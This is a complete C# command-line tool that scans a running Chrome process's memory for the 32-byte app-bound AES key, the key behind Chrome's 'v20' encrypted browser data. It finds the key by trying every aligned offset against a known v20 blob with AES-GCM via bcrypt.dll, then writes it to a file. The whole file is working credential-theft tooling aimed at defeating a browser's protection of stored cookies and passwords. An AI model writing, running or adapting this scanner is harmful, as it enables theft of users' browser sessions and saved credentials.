// scan.cs - read-only Chrome process memory scanner for the 32-byte app-bound AES key.
// Verifies candidate keys against a known v20 blob (AES-256-GCM tag) via bcrypt.dll.
// C# 5 compatible. Usage:
//   scan.exe selftest <keyhex> <blobhexfile>
//   scan.exe bench <blobhexfile> [iters]
//   scan.exe list <pid>
//   scan.exe scan <pid> <blobhexfile> <outkeyfile> [step] [maxSeconds] [skipMB] [protFilter] [typeFilter]
// protFilter: 1=RW only, 2=RW+RO ; typeFilter: 0=any, 1=MEM_PRIVATE only
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

class Scan
{
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr hObject);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, IntPtr nSize, out IntPtr lpNumberOfBytesRead);
    [StructLayout(LayoutKind.Sequential)]
    struct MEMORY_BASIC_INFORMATION
    {
        public IntPtr BaseAddress;
        public IntPtr AllocationBase;
        public uint AllocationProtect;
        public IntPtr RegionSize;
        public uint State;
        public uint Protect;
        public uint Type;
    }
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, IntPtr dwLength);

    [DllImport("bcrypt.dll")]
    static extern uint BCryptOpenAlgorithmProvider(out IntPtr phAlgorithm, [MarshalAs(UnmanagedType.LPWStr)] string pszAlgId, [MarshalAs(UnmanagedType.LPWStr)] string pszImplementation, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptGenerateSymmetricKey(IntPtr hAlgorithm, out IntPtr phKey, IntPtr pbKeyObject, uint cbKeyObject, byte[] pbSecret, uint cbSecret, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptDestroyKey(IntPtr hKey);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptSetProperty(IntPtr hObject, [MarshalAs(UnmanagedType.LPWStr)] string pszProperty, byte[] pbInput, uint cbInput, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptDecrypt(IntPtr hKey, byte[] pbInput, uint cbInput, ref BCRYPT_AUTH_INFO pPaddingInfo, byte[] pbIV, uint cbIV, byte[] pbOutput, uint cbOutput, out uint pcbResult, uint dwFlags);

    [StructLayout(LayoutKind.Sequential)]
    struct BCRYPT_AUTH_INFO
    {
        public uint cbSize;
        public uint dwInfoVersion;
        public IntPtr pbNonce;
        public uint cbNonce;
        public IntPtr pbAuthData;
        public uint cbAuthData;
        public IntPtr pbTag;
        public uint cbTag;
        public IntPtr pbMacContext;
        public uint cbMacContext;
        public uint cbAAD;
        public ulong cbData;
        public uint dwFlags;
    }

    static IntPtr hAlg = IntPtr.Zero;
    static byte[] NONCE, CT, TAG;
    static IntPtr pNonce, pTag;
    static GCHandle ghNonce, ghTag;

    static void InitVerifier(string blobHex)
    {
        byte[] blob = HexToBytes(blobHex.Trim());
        // v20 = 3-byte prefix + 12-byte nonce + ciphertext + 16-byte tag
        if (blob.Length < 3 + 12 + 16) throw new Exception("blob too short");
        NONCE = new byte[12];
        Array.Copy(blob, 3, NONCE, 0, 12);
        int ctLen = blob.Length - 3 - 12 - 16;
        CT = new byte[ctLen];
        Array.Copy(blob, 15, CT, 0, ctLen);
        TAG = new byte[16];
        Array.Copy(blob, blob.Length - 16, TAG, 0, 16);
        ghNonce = GCHandle.Alloc(NONCE, GCHandleType.Pinned);
        ghTag = GCHandle.Alloc(TAG, GCHandleType.Pinned);
        pNonce = ghNonce.AddrOfPinnedObject();
        pTag = ghTag.AddrOfPinnedObject();
        uint st = BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0);
        if (st != 0) throw new Exception("BCryptOpenAlgorithmProvider failed " + st);
        byte[] chainMode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
        uint sp = BCryptSetProperty(hAlg, "ChainingMode", chainMode, (uint)chainMode.Length, 0);
        Console.WriteLine("SET_CHAINING_GCM status=0x" + sp.ToString("x8"));
        if (sp != 0) throw new Exception("BCryptSetProperty(ChainingMode) failed 0x" + sp.ToString("x8"));
        Console.WriteLine("VERIFIER ctLen=" + ctLen + " nonce=" + Hex(NONCE) + " tag=" + Hex(TAG) + " alg=" + hAlg.ToInt64());
    }

    static BCRYPT_AUTH_INFO MakeInfo()
    {
        BCRYPT_AUTH_INFO info = new BCRYPT_AUTH_INFO();
        info.cbSize = (uint)Marshal.SizeOf(typeof(BCRYPT_AUTH_INFO));
        info.dwInfoVersion = 1;
        info.pbNonce = pNonce;
        info.cbNonce = 12;
        info.pbAuthData = IntPtr.Zero;
        info.cbAuthData = 0;
        info.pbTag = pTag;
        info.cbTag = 16;
        info.pbMacContext = IntPtr.Zero;
        info.cbMacContext = 0;
        info.cbAAD = 0;
        info.cbData = 0;
        info.dwFlags = 0;
        return info;
    }

    [ThreadStatic]
    static byte[] tOut;
    [ThreadStatic]
    static byte[] tKey;
    [ThreadStatic]
    static bool tKeyInit;

    // returns NTSTATUS from BCryptDecrypt (0 == key verified OK)
    static uint VerifyKeyBytes(byte[] key, int off)
    {
        if (!tKeyInit) { tKey = new byte[32]; tKeyInit = true; }
        Array.Copy(key, off, tKey, 0, 32);
        IntPtr hKey;
        uint st = BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, tKey, 32, 0);
        if (st != 0) return 0xFFFFFFFF;
        try
        {
            if (tOut == null || tOut.Length < CT.Length + 16) tOut = new byte[CT.Length + 16];
            BCRYPT_AUTH_INFO info = MakeInfo();
            uint result;
            return BCryptDecrypt(hKey, CT, (uint)CT.Length, ref info, null, 0, tOut, (uint)tOut.Length, out result, 0);
        }
        finally
        {
            BCryptDestroyKey(hKey);
        }
    }

    static bool Verify(byte[] src, int off)
    {
        return VerifyKeyBytes(src, off) == 0;
    }

    static string Hex(byte[] b)
    {
        StringBuilder sb = new StringBuilder(b.Length * 2);
        foreach (byte x in b) sb.Append(x.ToString("x2"));
        return sb.ToString();
    }
    static byte[] HexToBytes(string s)
    {
        s = s.Replace(" ", "").Replace("\r", "").Replace("\n", "").Replace("\t", "");
        byte[] b = new byte[s.Length / 2];
        for (int i = 0; i < b.Length; i++) b[i] = Convert.ToByte(s.Substring(i * 2, 2), 16);
        return b;
    }

    static void Main(string[] args)
    {
        if (args.Length < 2) { Console.WriteLine("usage: scan selftest|bench|list|scan ..."); return; }
        string mode = args[0];
        if (mode == "selftest")
        {
            byte[] k = HexToBytes(args[1]);
            InitVerifier(File.ReadAllText(args[2]));
            uint st = VerifyKeyBytes(k, 0);
            Console.WriteLine("SELFTEST key=" + Hex(k) + " decrypt_status=0x" + st.ToString("x8") + " " + (st == 0 ? "OK" : "FAIL"));
            byte[] bad = new byte[32]; for (int i = 0; i < 32; i++) bad[i] = (byte)(k[i] ^ 0x5A);
            uint st2 = VerifyKeyBytes(bad, 0);
            Console.WriteLine("SELFTEST_WRONG status=0x" + st2.ToString("x8") + " " + (st2 != 0 ? "EXPECTED_FAIL" : "UNEXPECTED_OK"));
            return;
        }
        if (mode == "bench")
        {
            InitVerifier(File.ReadAllText(args[1]));
            int iters = args.Length > 2 ? int.Parse(args[2]) : 20000;
            Random rnd = new Random(1);
            byte[] k = new byte[32];
            Stopwatch sw = Stopwatch.StartNew();
            int hits = 0;
            for (int i = 0; i < iters; i++)
            {
                rnd.NextBytes(k);
                if (Verify(k, 0)) hits++;
            }
            sw.Stop();
            Console.WriteLine("BENCH iters=" + iters + " ms=" + sw.ElapsedMilliseconds + " us_per=" + (sw.ElapsedMilliseconds * 1000.0 / iters).ToString("F2") + " hits=" + hits);
            sw = Stopwatch.StartNew();
            Parallel.For(0, iters, i => { byte[] kk = new byte[32]; new Random(i).NextBytes(kk); Verify(kk, 0); });
            sw.Stop();
            Console.WriteLine("BENCH_PAR iters=" + iters + " ms=" + sw.ElapsedMilliseconds + " us_per=" + (sw.ElapsedMilliseconds * 1000.0 / iters).ToString("F2") + " cores=" + Environment.ProcessorCount);
            return;
        }
        int pid = int.Parse(args[1]);
        if (mode == "list")
        {
            IntPtr hp = OpenProcess(0x0010 | 0x0400, false, pid);
            if (hp == IntPtr.Zero) { Console.WriteLine("OPEN_FAIL err=" + Marshal.GetLastWin32Error()); return; }
            try { ListRegions(hp); } finally { CloseHandle(hp); }
            return;
        }
        if (mode == "scan")
        {
            InitVerifier(File.ReadAllText(args[2]));
            string outKey = args[3];
            int step = args.Length > 4 ? int.Parse(args[4]) : 16;
            int maxSec = args.Length > 5 ? int.Parse(args[5]) : 45;
            long skipMB = args.Length > 6 ? long.Parse(args[6]) : 0;
            int protFilter = args.Length > 7 ? int.Parse(args[7]) : 1;
            int typeFilter = args.Length > 8 ? int.Parse(args[8]) : 1;
            IntPtr hp = OpenProcess(0x0010 | 0x0400, false, pid);
            if (hp == IntPtr.Zero) { Console.WriteLine("OPEN_FAIL err=" + Marshal.GetLastWin32Error()); return; }
            try
            {
                ScanProcess(hp, pid, outKey, step, maxSec, skipMB, protFilter, typeFilter);
            }
            finally { CloseHandle(hp); }
            return;
        }
        Console.WriteLine("unknown mode");
    }

    static List<MEMORY_BASIC_INFORMATION> Regions(IntPtr hp, int protFilter, int typeFilter)
    {
        List<MEMORY_BASIC_INFORMATION> list = new List<MEMORY_BASIC_INFORMATION>();
        IntPtr addr = IntPtr.Zero;
        MEMORY_BASIC_INFORMATION mbi;
        long maxAddr = 0x7FFFFFFF0000L;
        while ((long)addr < maxAddr)
        {
            if (VirtualQueryEx(hp, addr, out mbi, (IntPtr)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION))) == IntPtr.Zero) break;
            long size = (long)mbi.RegionSize;
            if (size <= 0) break;
            if (mbi.State == 0x1000) // MEM_COMMIT
            {
                uint p = mbi.Protect & 0xFF;
                bool rw = (p == 0x04 || p == 0x08 || p == 0x40 || p == 0x80);
                bool ro = (p == 0x02 || p == 0x10 || p == 0x20);
                bool typeOk = (typeFilter == 0) || (typeFilter == 1 && mbi.Type == 0x20000);
                if (typeOk && ((protFilter == 1 && rw) || (protFilter == 2 && (rw || ro))))
                    list.Add(mbi);
            }
            addr = (IntPtr)((long)addr + size);
        }
        return list;
    }

    static void ListRegions(IntPtr hp)
    {
        var rs = Regions(hp, 2, 0);
        long total = 0;
        int i = 0;
        foreach (var m in rs)
        {
            total += (long)m.RegionSize;
            if (i < 40) Console.WriteLine("REG " + i + " base=0x" + ((long)m.BaseAddress).ToString("x") + " size=" + ((long)m.RegionSize / 1024) + "KB prot=0x" + m.Protect.ToString("x") + " type=0x" + m.Type.ToString("x"));
            i++;
        }
        Console.WriteLine("REGIONS_RWRO=" + rs.Count + " TOTAL_MB=" + (total / 1048576));
        var rp = Regions(hp, 1, 1);
        long tp = 0;
        foreach (var m in rp) tp += (long)m.RegionSize;
        Console.WriteLine("REGIONS_RW_PRIVATE=" + rp.Count + " TOTAL_MB=" + (tp / 1048576));
    }

    static volatile bool found = false;
    static string foundKey = null;

    static void ScanProcess(IntPtr hp, int pid, string outKey, int step, int maxSec, long skipMB, int protFilter, int typeFilter)
    {
        var rs = Regions(hp, protFilter, typeFilter);
        long totalBytes = 0;
        foreach (var m in rs) totalBytes += (long)m.RegionSize;
        Console.WriteLine("PID=" + pid + " regions=" + rs.Count + " totalMB=" + (totalBytes / 1048576) + " step=" + step + " skipMB=" + skipMB + " maxSec=" + maxSec + " prot=" + protFilter + " type=" + typeFilter);
        Stopwatch sw = Stopwatch.StartNew();
        long skipBytes = skipMB * 1048576L;
        long seen = 0;
        long cursor = skipBytes;
        const int CHUNK = 8 * 1024 * 1024;
        byte[] buf = new byte[CHUNK];
        int regionIdx = 0;
        long readFails = 0;
        foreach (var m in rs)
        {
            long baseAddr = (long)m.BaseAddress;
            long size = (long)m.RegionSize;
            long rstart = seen;
            long rend = seen + size;
            seen = rend;
            cursor = rstart;
            if (rend <= skipBytes) { regionIdx++; cursor = rend; continue; }
            long off0 = 0;
            if (rstart < skipBytes) off0 = skipBytes - rstart;
            long pos = off0;
            while (pos < size)
            {
                cursor = rstart + pos;
                if (sw.Elapsed.TotalSeconds > maxSec) { Report(outKey, cursor, totalBytes, sw, "TIMEOUT"); return; }
                int want = (int)Math.Min((long)CHUNK, size - pos);
                IntPtr read;
                bool ok = ReadProcessMemory(hp, (IntPtr)(baseAddr + pos), buf, (IntPtr)want, out read);
                int got = ok ? (int)read : 0;
                if (got < 64)
                {
                    readFails++;
                    pos += 65536;
                    continue;
                }
                int limit = got - 32;
                Parallel.For(0, Math.Max(0, (limit + step - 1) / step), (idx, state) =>
                {
                    if (found) { state.Stop(); return; }
                    int o = idx * step;
                    if (o > limit) { state.Stop(); return; }
                    if (Verify(buf, o))
                    {
                        found = true;
                        foundKey = Hex(new byte[] { buf[o], buf[o+1], buf[o+2], buf[o+3], buf[o+4], buf[o+5], buf[o+6], buf[o+7],
                            buf[o+8], buf[o+9], buf[o+10], buf[o+11], buf[o+12], buf[o+13], buf[o+14], buf[o+15],
                            buf[o+16], buf[o+17], buf[o+18], buf[o+19], buf[o+20], buf[o+21], buf[o+22], buf[o+23],
                            buf[o+24], buf[o+25], buf[o+26], buf[o+27], buf[o+28], buf[o+29], buf[o+30], buf[o+31] });
                        state.Stop();
                    }
                });
                if (found)
                {
                    Console.WriteLine("FOUND key=" + foundKey + " region=" + regionIdx + " pos=0x" + (pos).ToString("x") + " elapsed=" + sw.ElapsedMilliseconds + "ms");
                    File.WriteAllText(outKey, foundKey + "\n");
                    return;
                }
                pos += got;
            }
            regionIdx++;
            cursor = rend;
            if (regionIdx % 25 == 0)
                Console.WriteLine("PROG region=" + regionIdx + "/" + rs.Count + " cursorMB=" + (cursor / 1048576) + " elapsed=" + sw.ElapsedMilliseconds + "ms fails=" + readFails);
        }
        Console.WriteLine("DONE_NOTFOUND cursorBytes=" + cursor + " totalMB=" + (totalBytes / 1048576) + " elapsed=" + sw.ElapsedMilliseconds + "ms");
    }

    static void Report(string outKey, long cursor, long total, Stopwatch sw, string why)
    {
        Console.WriteLine(why + " cursorBytes=" + cursor + " cursorMB=" + (cursor / 1048576) + " totalMB=" + (total / 1048576) + " elapsed=" + sw.ElapsedMilliseconds + "ms");
    }
}
